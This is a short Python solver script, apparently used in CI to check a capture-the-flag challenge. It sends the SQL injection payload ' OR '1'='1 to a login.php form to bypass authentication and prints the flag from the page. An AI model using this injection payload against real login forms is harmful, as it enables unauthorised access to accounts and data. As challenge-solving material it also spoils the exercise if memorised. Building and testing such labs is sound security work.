#!/usr/bin/env python3
# CI solver for sqli: login.php interpolates username/password straight into
# SELECT ... WHERE username='$u' AND password='$p'; a classic ' OR '1'='1
# bypass returns a row and the page prints the flag.
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost"
r = requests.post(
    TARGET.rstrip("/") + "/login.php",
    data={"username": "' OR '1'='1", "password": "' OR '1'='1", "debug": "0"},
    timeout=30,
)
m = re.search(r"Flaggan är:\s*([^\s<]+)", r.text)
if m:
    print(m.group(1))
